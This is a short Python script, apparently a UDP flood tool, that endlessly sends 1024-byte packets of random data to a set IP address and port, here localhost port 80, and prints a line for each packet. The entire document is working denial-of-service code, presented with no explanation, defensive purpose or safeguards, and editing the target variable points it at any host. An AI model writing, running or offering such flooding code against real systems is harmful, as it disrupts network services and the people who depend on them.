import socket
import random

target_ip = "127.0.0.1"
target_port = 80

sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)

bytes = random._urandom(1024)

while True:
    sock.sendto(bytes, (target_ip, target_port))
    print("UDP packet sent")